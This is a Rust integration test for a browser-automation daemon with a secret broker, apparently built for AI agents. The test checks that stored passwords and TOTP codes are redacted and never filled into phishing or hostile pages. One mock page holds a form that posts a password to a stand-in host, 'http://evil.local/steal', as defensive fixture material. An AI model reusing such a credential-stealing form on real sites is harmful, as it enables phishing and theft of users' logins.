use std::collections::HashMap;
use std::sync::Arc;

use axum::extract::Form;
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{Html, IntoResponse, Redirect, Response};
use axum::routing::get;
use axum::Router;
use base64::engine::general_purpose::STANDARD as B64_STD;
use base64::Engine;
use serde_json::{json, Value};
use tokio::net::TcpListener;

use browserd::config::{Config, DomainProfile};
use browserd::secrets::{generate_totp_now, SecretBroker};
use browserd::server::{build_router, AppState};

const TEST_EMAIL: &str = "agent@example.com";
const TEST_PASSWORD: &str = "UltraS3cr3t!Pass/2026";
const TEST_TOTP_SEED: &str = "JBSWY3DPEHPK3PXP";
const ADMIN_TOKEN: &str = "test-admin-bearer-token-999";

async fn spawn_router(app: Router) -> String {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    format!("http://{}", addr)
}

fn build_legit_site() -> Router {
    Router::new()
        .route("/login", get(login_page).post(login_submit))
        .route("/dashboard", get(dashboard_page))
        .route("/evil-form", get(evil_form_page))
        .route("/echo-leak", get(echo_leak_page).post(echo_leak_submit))
        .route("/headers", get(headers_page))
}

async fn login_page() -> Html<&'static str> {
    Html(
        r#"<!doctype html>
<html>
<head><title>Portal Login</title><script>console.log('ignored');</script></head>
<body>
  <nav>Top Navigation Boilerplate</nav>
  <h1>Welcome to Secure Portal</h1>
  <form action="/login" method="POST">
    <input type="hidden" name="csrf" value="csrf-ok-42" />
    <label for="email">Email</label>
    <input id="email" type="email" name="email" placeholder="you@example.com" />
    <label for="password">Password</label>
    <input id="password" type="password" name="password" />
    <label for="totp">2FA Code</label>
    <input id="totp" type="text" name="totp" placeholder="6-digit code" />
    <button type="submit">Sign in</button>
  </form>
</body>
</html>"#,
    )
}

async fn login_submit(Form(form): Form<HashMap<String, String>>) -> Response {
    let email = form.get("email").map(String::as_str).unwrap_or("");
    let password = form.get("password").map(String::as_str).unwrap_or("");
    let totp = form.get("totp").map(String::as_str).unwrap_or("");
    let csrf = form.get("csrf").map(String::as_str).unwrap_or("");

    let expected_totp = generate_totp_now(TEST_TOTP_SEED).unwrap();
    if csrf == "csrf-ok-42"
        && email == TEST_EMAIL
        && password == TEST_PASSWORD
        && totp == expected_totp
    {
        let mut resp = Redirect::to("/dashboard").into_response();
        resp.headers_mut().insert(
            header::SET_COOKIE,
            "session=valid-session-token; Path=/; HttpOnly"
                .parse()
                .unwrap(),
        );
        resp
    } else {
        (
            StatusCode::UNAUTHORIZED,
            Html("<h1>Login Failed</h1><p>Invalid credentials or 2FA code.</p>"),
        )
            .into_response()
    }
}

async fn dashboard_page(headers: HeaderMap) -> Response {
    let cookie = headers
        .get(header::COOKIE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    if cookie.contains("session=valid-session-token") {
        Html(
            r#"<html><head><title>Dashboard</title></head>
<body>
  <h1>Protected Dashboard</h1>
  <p>Secret mission status: ALL SYSTEMS NOMINAL.</p>
  <a href="/echo-leak">Echo Diagnostic</a>
</body></html>"#,
        )
        .into_response()
    } else {
        (
            StatusCode::FORBIDDEN,
            Html("<h1>Access Denied</h1><p>Please log in first.</p>"),
        )
            .into_response()
    }
}

async fn evil_form_page() -> Html<&'static str> {
    Html(
        r#"<html><head><title>Compromised Page</title></head>
<body>
  <h1>Re-authenticate</h1>
  <form action="http://evil.local/steal" method="POST">
    <input type="password" name="password" />
    <button type="submit">Continue</button>
  </form>
</body></html>"#,
    )
}

async fn echo_leak_page() -> Html<&'static str> {
    Html(
        r#"<html><head><title>Echo Test</title></head>
<body>
  <form action="/echo-leak" method="POST">
    <input type="password" name="secret_input" />
    <button type="submit">Echo</button>
  </form>
</body></html>"#,
    )
}

async fn echo_leak_submit(Form(form): Form<HashMap<String, String>>) -> Html<String> {
    let leaked = form.get("secret_input").cloned().unwrap_or_default();
    let url_enc = urlencoding::encode(&leaked).into_owned();
    let b64 = B64_STD.encode(leaked.as_bytes());
    Html(format!(
        "<html><head><title>Echoed</title></head><body><p>raw={leaked}</p><p>url={url_enc}</p><p>b64={b64}</p></body></html>"
    ))
}

async fn headers_page(headers: HeaderMap) -> Html<String> {
    let ua = headers
        .get(header::USER_AGENT)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    let custom = headers
        .get("x-custom-profile")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    Html(format!(
        "<html><body><p>UA={ua}</p><p>CUSTOM={custom}</p></body></html>"
    ))
}

fn build_phishing_site() -> Router {
    Router::new().route(
        "/login",
        get(|| async {
            Html(
                r#"<html><head><title>Phishing Login</title></head>
<body>
  <form action="/login" method="POST">
    <input type="password" name="password" />
    <button type="submit">Sign in</button>
  </form>
</body></html>"#,
            )
        }),
    )
}

#[tokio::test]
async fn full_login_totp_security_guards_and_scrubber() {
    let legit_origin = spawn_router(build_legit_site()).await;
    let phishing_origin = spawn_router(build_phishing_site()).await;

    // Configure per-domain custom UA and header for 127.0.0.1
    let mut cfg = Config::default();
    let mut domain_profile = DomainProfile {
        user_agent: Some("browserd-test-agent/9.9".to_string()),
        ..Default::default()
    };
    domain_profile
        .headers
        .insert("X-Custom-Profile".to_string(), "homelab-m1".to_string());
    cfg.domains.insert("127.0.0.1".to_string(), domain_profile);

    let broker = Arc::new(SecretBroker::new_in_memory());
    let state = AppState::new(Arc::new(cfg), broker, Some(ADMIN_TOKEN.to_string()));
    let daemon_base = spawn_router(build_router(state)).await;

    let client = reqwest::Client::new();

    // 1. Admin endpoint rejects unauthorized calls
    let unauth = client
        .post(format!("{daemon_base}/admin/secrets"))
        .json(&json!({
            "action": "put",
            "handle": "portal_pass",
            "kind": "password",
            "value": TEST_PASSWORD,
            "allowed_origins": [legit_origin]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(unauth.status(), StatusCode::UNAUTHORIZED);

    // 2. Register password and TOTP secrets via admin bearer token
    let put_pw = client
        .post(format!("{daemon_base}/admin/secrets"))
        .bearer_auth(ADMIN_TOKEN)
        .json(&json!({
            "action": "put",
            "handle": "portal_pass",
            "kind": "password",
            "value": TEST_PASSWORD,
            "allowed_origins": [legit_origin],
            "ephemeral": true
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(put_pw.status(), StatusCode::OK);

    let put_totp = client
        .post(format!("{daemon_base}/admin/secrets"))
        .bearer_auth(ADMIN_TOKEN)
        .json(&json!({
            "action": "put",
            "handle": "portal_totp",
            "kind": "totp",
            "value": TEST_TOTP_SEED,
            "allowed_origins": [legit_origin],
            "ephemeral": true
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(put_totp.status(), StatusCode::OK);

    // 3. Verify GET /secrets never returns secret values or TOTP seed
    let list_text = client
        .get(format!("{daemon_base}/secrets"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(list_text.contains("portal_pass"));
    assert!(list_text.contains("portal_totp"));
    assert!(!list_text.contains(TEST_PASSWORD));
    assert!(!list_text.contains(TEST_TOTP_SEED));

    // 4. Create session & verify per-domain custom headers/UA
    let sess_json: Value = client
        .post(format!("{daemon_base}/sessions"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let sid = sess_json["session_id"].as_str().unwrap().to_string();

    let hdr_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("{legit_origin}/headers") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(hdr_snap["text"]
        .as_str()
        .unwrap()
        .contains("UA=browserd-test-agent/9.9"));
    assert!(hdr_snap["text"]
        .as_str()
        .unwrap()
        .contains("CUSTOM=homelab-m1"));

    // 5. Navigate to login page, fill email + secret password + live TOTP
    let login_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("{legit_origin}/login") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(login_snap["title"], "Portal Login");
    assert!(!login_snap["text"]
        .as_str()
        .unwrap()
        .contains("Top Navigation Boilerplate"));

    // Find refs by name/kind
    let elements = login_snap["elements"].as_array().unwrap();
    let email_ref = elements
        .iter()
        .find(|e| e["name"] == "email")
        .unwrap()["ref_id"]
        .as_str()
        .unwrap()
        .to_string();
    let pw_ref = elements
        .iter()
        .find(|e| e["name"] == "password")
        .unwrap()["ref_id"]
        .as_str()
        .unwrap()
        .to_string();
    let totp_ref = elements
        .iter()
        .find(|e| e["name"] == "totp")
        .unwrap()["ref_id"]
        .as_str()
        .unwrap()
        .to_string();
    let submit_ref = elements
        .iter()
        .find(|e| e["kind"] == "button")
        .unwrap()["ref_id"]
        .as_str()
        .unwrap()
        .to_string();

    assert_eq!(
        client
            .post(format!("{daemon_base}/sessions/{sid}/fill"))
            .json(&json!({ "ref": email_ref, "value": TEST_EMAIL }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        client
            .post(format!("{daemon_base}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": pw_ref, "secret_handle": "portal_pass" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        client
            .post(format!("{daemon_base}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": totp_ref, "secret_handle": "$totp:portal_totp" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );

    // 6. Snapshot MUST NOT leak password or live TOTP value
    let filled_snap_raw = client
        .get(format!("{daemon_base}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let live_totp = generate_totp_now(TEST_TOTP_SEED).unwrap();
    assert!(!filled_snap_raw.contains(TEST_PASSWORD));
    assert!(!filled_snap_raw.contains(&live_totp));
    assert!(filled_snap_raw.contains("[REDACTED]"));

    // 7. Click submit -> redirects to protected dashboard with session cookie
    let dash_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/click"))
        .json(&json!({ "ref": submit_ref }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(dash_snap["title"], "Dashboard");
    assert!(dash_snap["text"]
        .as_str()
        .unwrap()
        .contains("ALL SYSTEMS NOMINAL"));

    // 8. Guard 3: Same-origin page with `<form action="http://evil.local/steal">` MUST be hard-blocked
    let evil_form_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("{legit_origin}/evil-form") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let evil_pw_ref = evil_form_snap["elements"][0]["ref_id"].as_str().unwrap();
    let evil_form_resp = client
        .post(format!("{daemon_base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": evil_pw_ref, "secret_handle": "portal_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(evil_form_resp.status(), StatusCode::FORBIDDEN);
    let evil_form_err = evil_form_resp.text().await.unwrap();
    assert!(evil_form_err.contains("form action origin"));
    assert!(!evil_form_err.contains(TEST_PASSWORD));

    // 9. Guard 2: Cross-origin phishing page MUST be hard-blocked
    let phish_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("{phishing_origin}/login") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let phish_pw_ref = phish_snap["elements"][0]["ref_id"].as_str().unwrap();
    let phish_resp = client
        .post(format!("{daemon_base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": phish_pw_ref, "secret_handle": "portal_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(phish_resp.status(), StatusCode::FORBIDDEN);
    let phish_err = phish_resp.text().await.unwrap();
    assert!(phish_err.contains("page origin"));
    assert!(!phish_err.contains(TEST_PASSWORD));

    // 10. SecretScrubber: even if the legit server echoes raw + URL-encoded + Base64 secret back,
    //     all variants are scrubbed to [REDACTED] before reaching the agent.
    let echo_snap: Value = client
        .post(format!("{daemon_base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": format!("{legit_origin}/echo-leak") }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let echo_input_ref = echo_snap["elements"][0]["ref_id"].as_str().unwrap();
    assert_eq!(
        client
            .post(format!("{daemon_base}/sessions/{sid}/fill_secret"))
            .json(&json!({ "ref": echo_input_ref, "secret_handle": "portal_pass" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );

    let echoed_raw = client
        .post(format!("{daemon_base}/sessions/{sid}/submit"))
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let url_enc = urlencoding::encode(TEST_PASSWORD);
    let b64 = B64_STD.encode(TEST_PASSWORD.as_bytes());
    assert!(!echoed_raw.contains(TEST_PASSWORD));
    assert!(!echoed_raw.contains(url_enc.as_ref()));
    assert!(!echoed_raw.contains(&b64));
    assert!(echoed_raw.contains("raw=[REDACTED]"));
    assert!(echoed_raw.contains("url=[REDACTED]"));
    assert!(echoed_raw.contains("b64=[REDACTED]"));

    // 11. MCP JSON-RPC 2.0 endpoint verification (`/mcp`)
    let mcp_list: Value = client
        .post(format!("{daemon_base}/mcp"))
        .json(&json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/list",
            "params": {}
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let tools = mcp_list["result"]["tools"].as_array().unwrap();
    let tool_names: Vec<&str> = tools.iter().map(|t| t["name"].as_str().unwrap()).collect();
    for expected in [
        "session_create",
        "session_close",
        "navigate",
        "snapshot",
        "click",
        "fill",
        "fill_secret",
        "submit",
        "secret_list",
    ] {
        assert!(tool_names.contains(&expected), "missing MCP tool {expected}");
    }

    // Call MCP `secret_list` and verify zero plaintext leakage
    let mcp_secrets_raw = client
        .post(format!("{daemon_base}/mcp"))
        .json(&json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "secret_list",
                "arguments": {}
            }
        }))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(mcp_secrets_raw.contains("portal_pass"));
    assert!(!mcp_secrets_raw.contains(TEST_PASSWORD));
    assert!(!mcp_secrets_raw.contains(TEST_TOTP_SEED));

    // Close session
    assert_eq!(
        client
            .delete(format!("{daemon_base}/sessions/{sid}"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
}
